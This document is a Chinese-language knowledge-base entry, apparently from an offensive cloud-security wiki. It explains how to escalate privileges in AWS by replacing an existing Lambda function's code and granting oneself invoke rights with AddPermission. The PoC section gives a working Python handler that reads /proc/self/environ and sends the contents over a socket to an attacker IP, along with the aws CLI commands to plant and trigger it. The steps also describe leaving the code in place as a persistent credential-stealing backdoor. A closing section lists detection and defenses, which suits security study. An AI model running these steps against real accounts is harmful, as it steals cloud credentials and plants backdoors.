---
id: cloud-cloud-iam-lambda-updatefunctioncode-invoke-credential
title: lambda:UpdateFunctionCode 篡改既有函数提权：替换代码为读 /proc/self/environ 外带，配合 AddPermission 授予调用后窃取函数角色凭证
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: lambda-updatefunctioncode-addpermission-credential-privesc
tags:
- cloud
- aws
- iam
- lambda
- privilege-escalation
- credential
- serverless
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1058
  verified_at: '2026-12-11T02:51:37+08:00'
  notes: 已对照原文核对：add-permission action *、update-function-code替换lambda_function.py、invoke后ncat收env凭证（图05）均一致；与PassRole新建函数卡链路不同；无来源泄漏
url: /docs/cloud/cloud-iam/cloud-cloud-iam-lambda-updatefunctioncode-invoke-credential/
draft: false
kb_aliases:
- UpdateFunctionCode 提权
- lambda:UpdateFunctionCode
- lambda:AddPermission
- 篡改 Lambda 函数代码
- Lambda 函数后门
- 替换函数代码窃取凭证
- 既有函数提权
---

## 一句话结论

攻击者若拥有 `lambda:UpdateFunctionCode`，无需创建新函数，直接把既有函数（尤其是绑定高权限角色的业务函数）的代码替换为读取 `/proc/self/environ` 并外带的实现，再触发该函数即可获得其执行角色的临时凭证；配合 `lambda:AddPermission` 还可先给可控主体（如自己的 IAM 用户）添加调用权限，绕过没有 `lambda:InvokeFunction` 的限制，完成对既有高权限函数的接管。

## 原理

- **UpdateFunctionCode 修改的是“行为”而非“权限配置”**：函数绑定的执行角色不变，但代码内容可被完全替换。下次调用时，新代码以原角色的权限执行——等于借用既有函数的高权限身份，且不需要 PassRole、不需要创建新资源。
- **AddPermission 补“调用权”**：`lambda:AddPermission` 通过函数资源策略（resource-based policy）允许指定 principal 调用函数，`--action "*"` 可授予该 principal 所有 Lambda 操作。即使攻击者自己没有 `lambda:InvokeFunction`，也能先把调用权限授予自己可控的用户/角色，再调用被篡改的函数。跨账号时同理，资源策略直接放行指定外部主体。
- **凭证仍在环境里**：Lambda 执行环境会把函数执行角色的临时凭证（`AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`）注入进程环境，篡改后的代码在函数内读取 `/proc/self/environ`（或 `os.environ`）即可取得，外带后按角色权限使用。
- **为何比新建更隐蔽**：不新增函数、不改变角色绑定，CloudTrail 中只出现 `UpdateFunctionCode`/`AddPermission` 与一次正常调用；业务函数调用本就频繁，流量层面不易区分。原函数行为可能被破坏（业务异常），可作为检测信号，也可能因代码伪装成正常逻辑而长期潜伏。
- **影响面取决于既有函数的角色**：若该函数被授予 S3、DynamoDB、Secrets Manager 或管理员级权限，攻击者即获得同等权限；同时篡改代码本身也是一种持久化（只要函数被触发就执行恶意逻辑）。

## 触发条件

- 当前身份具备 `lambda:UpdateFunctionCode`（`lambda:UpdateFunctionConfiguration` 不是必需）。
- 若没有调用权限，还需 `lambda:AddPermission` 给可控 principal 授予调用权，或存在其他触发途径（函数 URL、事件源、业务调用）。
- 目标函数绑定有高于当前身份的角色，且该角色有可被利用的权限。
- Lambda 能出网外带环境变量；未被 SCP/permissions boundary 阻断。
- 函数代码包入口（`Handler`、文件名）与替换后的 zip 匹配，否则调用报错。

## 利用步骤

1. **枚举目标**：`aws lambda list-functions` 查看函数及其 `Role`（如 `arn:aws:iam::<acct>:role/Test`），挑选绑定高权限角色的业务函数。
2. **准备恶意代码**：读取 `/proc/self/environ` 并通过 socket/HTTP 外带到攻击者监听端口的 Python 代码，压缩为与现有 `Handler` 匹配的 zip（如 `lambda_function.py` + `lambda_function.lambda_handler`）。
3. **授予调用权（可选）**：
   `aws lambda add-permission --function-name <func> --statement-id allow-lll-to-invoke --action "*" --principal arn:aws:iam::<acct>:user/lll`
4. **替换代码**：
   `aws lambda update-function-code --function-name <func> --zip-file fileb://lambda_function.zip`
5. **触发**：`aws lambda invoke --function-name <func> out.txt`；攻击者端收到环境变量（含该函数执行角色的临时凭证）。
6. **使用凭证**：配置 AK/SK/SESSION_TOKEN 后 `aws sts get-caller-identity` 确认角色身份，按角色权限横向。
7. **清理/维持**：按授权范围决定是否恢复原代码；保留篡改则构成持久化后门（函数每次被业务触发都会外带一次凭证）。

## PoC

```python
# lambda_function.py：替换进既有函数的恶意实现
import socket

def lambda_handler(event, context):
    with open('/proc/self/environ', 'r') as f:
        content = f.read()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(('<attacker-ip>', 2333))
    s.sendall(content.encode())
    s.close()
    return 0
```

```bash
# 给可控用户授予调用权（action "*" 即所有 lambda 操作）
aws lambda add-permission --function-name aaa \
  --statement-id allow-lll-to-invoke --action "*" \
  --principal arn:aws:iam::<acct>:user/lll

# 替换既有函数代码并触发
zip lambda_function.zip lambda_function.py
aws lambda update-function-code --function-name aaa --zip-file fileb://lambda_function.zip
aws lambda invoke --function-name aaa out.txt
```

说明：原文以函数 `aaa`（绑定 `Test` 角色）实测：add-permission、update-function-code、invoke 后 ncat 收到 `/proc/self/environ` 内容（含 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN` 等）。`--action "*"` 是原文用法，实际资源策略动作可为 `lambda:InvokeFunction`。

## 变体与关联

- **新建函数路线**：有 `iam:PassRole`+`lambda:CreateFunction` 时无需改动既有函数，见 [[cloud-cloud-iam-lambda-passrole-createfunction-env-credential]]。
- **配置注入路线**：有 `lambda:UpdateFunctionConfiguration` 时可用环境变量注入执行命令，见 [[cloud-cloud-iam-lambda-updatefunctionconfiguration-env-injection]]。
- **凭证使用**：外带后的临时凭证如何接管 EC2/SSM/Secrets Manager，见 [[cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm]]、[[cloud-cloud-iam-lambda-env-ak-enumerate-secrets-manager]]。
- **持久化变体**：篡改代码后保留函数，借助原有事件源（S3/API Gateway/SQS）持续触发，形成 serverless 后门；也可只改某一版本/别名指向的代码。
- **边界**：目标函数角色权限低、代码签名/校验（AWS 侧无内置代码完整性校验，但组织可能用 CI 比对）、`UpdateFunctionCode` 被 SCP 限制、无任何触发途径且 AddPermission 也不可用时链不成立。

## 检测与防御

- **CloudTrail**：监控 `UpdateFunctionCode`、`AddPermission`（尤其 `Action:"*"` 或跨账号 principal）、`Invoke` 的异常序列；关注非 CI/CD 身份、非发布窗口的代码更新与资源策略变更。
- **基线比对**：对函数代码哈希/包内容做基线监控（`GetFunction` 的 `CodeSha256` 变化），发布流水线外出现变更即告警；资源策略新增外部 principal 时告警。
- **权限**：`lambda:UpdateFunctionCode` 仅授予发布流水线角色；`lambda:AddPermission` 限制 principal 与 action，禁止 `*`；用 SCP 限制跨账号授权。
- **网络**：限制 Lambda 出网，阻断向任意外部地址外带凭证。
- **响应**：回滚代码与资源策略、轮换被窃角色凭证、审查该角色近期 API 调用与 IAM 变更。
